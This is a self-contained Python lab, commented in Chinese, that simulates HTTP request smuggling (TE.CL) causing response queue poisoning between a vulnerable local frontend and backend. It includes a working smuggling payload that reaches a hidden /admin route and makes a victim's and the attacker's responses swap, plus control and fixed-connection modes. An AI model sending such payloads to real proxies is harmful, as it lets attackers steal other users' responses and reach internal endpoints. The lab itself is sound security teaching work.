#!/usr/bin/env python3
# 响应队列投毒（response queue poisoning）本地靶场：
#   前端把多个客户端请求复用到同一条后端 TCP 连接，按「一请求一响应」顺序转发；
#   客户端 A 发一条声明 Content-Length 偏小的 TE.CL 请求，后端按 CL 只吃前半段，
#   剩余 48 字节被后端当成下一条请求（A 走私的 GET /admin）。
#   于是后端响应队列里多出一条属于 A 的响应：
#     - 受害者 B 的请求被前端转发后，取到的是 A 的那条走私响应（B 收到 FLAG）；
#     - A 再发一条 /me，取到的是 B 的真实响应（A 拿到 user=B）。
# 用法：python projects/web/lab08-tecl/queue_poison.py [--control|--exploit|--fixed]
# 全部只监听 127.0.0.1 临时端口，不联网；纯标准库，不需要 hyper-h2。
import queue
import socket
import sys
import threading

FLAG = b"FLAG{queue_poisoned}"

# 走私尾巴：48 字节（与 F5/TE.CL 十字节块的经典尺寸一致）
TAIL = b"GET /admin HTTP/1.1\r\nX-Internal: 1\r\nX-P: 123\r\n\r\n"
# chunk 头 10 字节：0x30 = 48 字节块数据；后端只吃这 10 字节
CHUNK_HEAD = b"30;pad=x\r\n"

# A#1：TE.CL。前端按 TE 收完整 chunked 体并整段转发；后端按 CL=10 切片。
ATTACK = (
    b"POST / HTTP/1.1\r\n"
    b"Host: victim\r\n"
    b"Content-Length: 10\r\n"
    b"Transfer-Encoding: chunked\r\n"
    b"\r\n"
    + CHUNK_HEAD
    + TAIL
    + b"\r\n0\r\n\r\n"
)
# 对照用的正常 A#1：无二次请求
CLEAN_A1 = b"POST / HTTP/1.1\r\nHost: victim\r\nContent-Length: 0\r\n\r\n"
# 受害者 B：真实响应里应出现 user=B
B_REQ = b"GET /me HTTP/1.1\r\nHost: victim\r\nX-User: B\r\n\r\n"
# A#2：攻击者用来「取走」队列里下一条响应的后续请求
A2_REQ = b"GET /me HTTP/1.1\r\nHost: victim\r\nX-User: A\r\n\r\n"


def parse_head(buf):
    """返回 (header_end, method, path, headers)；不完整返回 None。"""
    end = buf.find(b"\r\n\r\n")
    if end < 0:
        return None
    head = buf[:end].decode("latin1")
    lines = head.split("\r\n")
    parts = lines[0].split(" ")
    if len(parts) < 2:
        return None
    method, path = parts[0], parts[1]
    headers = {}
    for line in lines[1:]:
        if ":" in line:
            k, v = line.split(":", 1)
            headers[k.strip().lower()] = v.strip()
    return end, method, path, headers


def chunked_end(buf, start):
    """返回 body 结束位置；数据不够返回 None；格式错返回 'bad'。"""
    p = start
    while True:
        line_end = buf.find(b"\r\n", p)
        if line_end < 0:
            return None
        line = buf[p:line_end]
        semi = line.find(b";")
        size_str = (line[:semi] if semi >= 0 else line).strip()
        if not size_str or any(c not in b"0123456789abcdefABCDEF" for c in size_str):
            return "bad"
        size = int(size_str, 16)
        p = line_end + 2
        if size == 0:
            if buf[p:p + 2] == b"\r\n":
                return p + 2
            trailer_end = buf.find(b"\r\n\r\n", p)
            if trailer_end < 0:
                return None
            return trailer_end + 4
        p += size
        if len(buf) < p + 2:
            return None
        if buf[p:p + 2] != b"\r\n":
            return "bad"
        p += 2


def front_end_of(buf, h):
    """前端解析：TE 优先（这正是被利用的信任方向）。"""
    end, _method, _path, headers = h
    te = headers.get("transfer-encoding", "").lower()
    if "chunked" in te:
        return chunked_end(buf, end + 4)
    try:
        cl = int(headers.get("content-length", "0") or "0")
    except ValueError:
        return "bad"
    return end + 4 + cl


def backend_end_of(buf, h):
    """后端解析：CL 优先（易受攻击配置）。"""
    end, _method, _path, headers = h
    if "content-length" in headers:
        try:
            cl = int(headers["content-length"])
        except ValueError:
            return "bad"
        return end + 4 + cl
    te = headers.get("transfer-encoding", "").lower()
    if "chunked" in te:
        return chunked_end(buf, end + 4)
    return end + 4


def backend_response(method, path, headers):
    if path == "/admin" and headers.get("x-internal") == "1":
        return b"200 OK", FLAG
    if path == "/me":
        return b"200 OK", b"user=" + headers.get("x-user", "?").encode("latin1")
    if path == "/" and method == "POST":
        return b"200 OK", b"queued-ok"
    if path == "/":
        return b"200 OK", b"OK"
    return b"404 Not Found", b"not found"


def read_one_response(sock, buf):
    """从 sock 读第一条完整响应；返回 (resp_bytes, 剩余 buf)。"""
    while True:
        h = parse_head(buf)
        if h is not None:
            end, _method, _path, headers = h
            try:
                cl = int(headers.get("content-length", "0") or "0")
            except ValueError:
                cl = 0
            total = end + 4 + cl
            if len(buf) >= total:
                return buf[:total], buf[total:]
        chunk = sock.recv(65536)
        if not chunk:
            raise OSError("upstream closed before a full response")
        buf += chunk


# ---------------- 后端：一条 TCP 连接顺序处理多请求、按序回包 ----------------
def backend_handle(conn):
    buf = b""
    try:
        while True:
            data = conn.recv(65536)
            if not data:
                break
            buf += data
            while True:
                # 容错：跳过请求间空行，以及 TE.CL 残留的 chunked 终止块。
                # 真实后端可能直接 400/关连接；本靶场建模「能存活」的这一类，
                # 因为只有连接存活，响应队列投毒才有下一个请求可错配。
                moved = False
                while buf.startswith(b"\r\n"):
                    buf = buf[2:]
                    moved = True
                if buf.startswith(b"0\r\n\r\n"):
                    buf = buf[5:]
                    moved = True
                if moved:
                    continue
                h = parse_head(buf)
                if h is None:
                    break
                body_end = backend_end_of(buf, h)
                if body_end is None or body_end == "bad":
                    break
                if len(buf) < body_end:
                    break
                _end, method, path, headers = h
                status, body = backend_response(method, path, headers)
                conn.sendall(
                    b"HTTP/1.1 " + status + b"\r\nContent-Length: "
                    + str(len(body)).encode() + b"\r\n\r\n" + body
                )
                buf = buf[body_end:]
    except OSError:
        pass
    finally:
        try:
            conn.close()
        except OSError:
            pass


class Backend:
    def __init__(self):
        self.sock = socket.socket()
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(("127.0.0.1", 0))
        self.sock.listen(32)
        self.port = self.sock.getsockname()[1]
        threading.Thread(target=self._serve, daemon=True).start()

    def _serve(self):
        while True:
            try:
                conn, _ = self.sock.accept()
            except OSError:
                return
            threading.Thread(target=backend_handle, args=(conn,), daemon=True).start()

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


# ---------------- 前端：多客户端复用同一条后端连接，按序配响应 ----------------
class Frontend:
    """vulnerable：一条上游连接 + FIFO 转发 + 一请求一响应。
    fixed：每个请求新开一条上游连接，读完一条响应就关，走私尾巴随连接丢弃。"""

    def __init__(self, backend_port, fixed=False):
        self.backend_port = backend_port
        self.fixed = fixed
        self.sock = socket.socket()
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(("127.0.0.1", 0))
        self.sock.listen(32)
        self.port = self.sock.getsockname()[1]
        self.q = queue.Queue()
        threading.Thread(target=self._serve, daemon=True).start()
        threading.Thread(target=self._worker, daemon=True).start()

    def _serve(self):
        while True:
            try:
                conn, _ = self.sock.accept()
            except OSError:
                return
            threading.Thread(target=self._client, args=(conn,), daemon=True).start()

    def _client(self, conn):
        """按前端自己的规则（TE 优先）切出完整请求，交给单 worker 按序转发。"""
        buf = b""
        try:
            while True:
                data = conn.recv(65536)
                if not data:
                    return
                buf += data
                while True:
                    h = parse_head(buf)
                    if h is None:
                        break
                    body_end = front_end_of(buf, h)
                    if body_end is None or body_end == "bad":
                        break
                    if len(buf) < body_end:
                        break
                    raw = buf[:body_end]
                    buf = buf[body_end:]
                    self.q.put((raw, conn))
        except OSError:
            return

    def _worker(self):
        up = None
        upbuf = b""
        while True:
            item = self.q.get()
            if item is None:
                return
            raw, conn = item
            try:
                if self.fixed:
                    up = socket.create_connection(
                        ("127.0.0.1", self.backend_port), timeout=2
                    )
                    up.sendall(raw)
                    resp, _ = read_one_response(up, b"")
                    conn.sendall(resp)
                    up.close()
                    up = None
                else:
                    if up is None:
                        up = socket.create_connection(
                            ("127.0.0.1", self.backend_port), timeout=2
                        )
                        upbuf = b""
                    up.sendall(raw)
                    resp, upbuf = read_one_response(up, upbuf)
                    conn.sendall(resp)
            except OSError:
                try:
                    conn.close()
                except OSError:
                    pass

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


# ---------------- 场景与断言 ----------------
def connect(port):
    s = socket.create_connection(("127.0.0.1", port), timeout=3)
    s.settimeout(3)
    return s


def read_one(sock):
    buf = b""
    try:
        while True:
            h = parse_head(buf)
            if h is not None:
                end, _m, _p, headers = h
                try:
                    cl = int(headers.get("content-length", "0") or "0")
                except ValueError:
                    cl = 0
                total = end + 4 + cl
                if len(buf) >= total:
                    return buf[:total]
            chunk = sock.recv(65536)
            if not chunk:
                return buf
            buf += chunk
    except OSError:
        return buf


def marker(resp):
    if not resp:
        return "(empty)"
    line = resp.split(b"\r\n")[0].decode("latin1", "replace")
    i = resp.find(b"\r\n\r\n")
    body = resp[i + 4:].decode("latin1", "replace") if i >= 0 else ""
    return f"{line} :: {body}"


def run_case(attack, fixed):
    """返回 (A#1, B, A#2) 三条响应；顺序：A#1 -> B -> A#2。"""
    backend = Backend()
    front = Frontend(backend.port, fixed=fixed)
    a = b = None
    try:
        a = connect(front.port)
        a.sendall(ATTACK if attack else CLEAN_A1)
        a1 = read_one(a)

        b = connect(front.port)
        b.sendall(B_REQ)
        b1 = read_one(b)

        a.sendall(A2_REQ)
        a2 = read_one(a)
        return a1, b1, a2
    finally:
        for s in (a, b):
            if s is not None:
                try:
                    s.close()
                except OSError:
                    pass
        front.close()
        backend.close()


def main(argv=None):
    argv = list(sys.argv[1:] if argv is None else argv)
    mode = "all"
    if "--control" in argv:
        mode = "control"
    elif "--exploit" in argv:
        mode = "exploit"
    elif "--fixed" in argv:
        mode = "fixed"

    assert len(TAIL) == 48, len(TAIL)
    assert len(CHUNK_HEAD) == 10, len(CHUNK_HEAD)

    failed = 0

    def check(name, ok, detail=""):
        nonlocal failed
        print(f"{'PASS' if ok else 'FAIL'} {name}" + (f" :: {detail}" if detail else ""))
        if not ok:
            failed += 1

    total = 0
    if mode in ("all", "control"):
        a1, b1, a2 = run_case(attack=False, fixed=False)
        print(f"[control] A#1 -> {marker(a1)}")
        print(f"[control] B   -> {marker(b1)}")
        print(f"[control] A#2 -> {marker(a2)}")
        ok = (
            b"queued-ok" in a1
            and b"user=B" in b1
            and b"user=A" in a2
            and FLAG not in b1
        )
        check(
            "v5-control: 共享连接 + 正常请求，A/B 各拿各的响应",
            ok,
            f"A#1[{marker(a1)}] B[{marker(b1)}] A#2[{marker(a2)}]",
        )
        total += 1

    if mode in ("all", "exploit"):
        a1, b1, a2 = run_case(attack=True, fixed=False)
        print(f"[exploit] A#1 -> {marker(a1)}")
        print(f"[exploit] B   -> {marker(b1)}")
        print(f"[exploit] A#2 -> {marker(a2)}")
        print("[exploit] 声明 CL=10，后端只吃 10 字节 chunk 头，余下 48 字节被当成下一条请求")
        ok = (
            b"queued-ok" in a1
            and FLAG in b1
            and b"user=B" in a2
            and b"user=A" not in a2
        )
        check(
            "v5-exploit: B 收到 A 的走私响应，A#2 收到 B 的真实响应",
            ok,
            f"B[{marker(b1)}] A#2[{marker(a2)}]",
        )
        total += 1

    if mode in ("all", "fixed"):
        a1, b1, a2 = run_case(attack=True, fixed=True)
        print(f"[fixed] A#1 -> {marker(a1)}")
        print(f"[fixed] B   -> {marker(b1)}")
        print(f"[fixed] A#2 -> {marker(a2)}")
        ok = (
            b"queued-ok" in a1
            and b"user=B" in b1
            and b"user=A" in a2
            and FLAG not in b1
        )
        check(
            "v5-fixed: 每请求独立上游连接，B/A#2 各拿各的响应",
            ok,
            f"A#1[{marker(a1)}] B[{marker(b1)}] A#2[{marker(a2)}]",
        )
        total += 1

    suffix = "" if mode == "all" else f"，{mode} 模式"
    if failed == 0:
        print(f"WEB_QUEUE_POISON: PASS ({total} 断言，全绿{suffix})")
    else:
        print(f"WEB_QUEUE_POISON: FAIL ({failed} 条失败)")
    return 0 if failed == 0 else 1


if __name__ == "__main__":
    sys.stdout.reconfigure(encoding="utf-8")
    sys.exit(main())
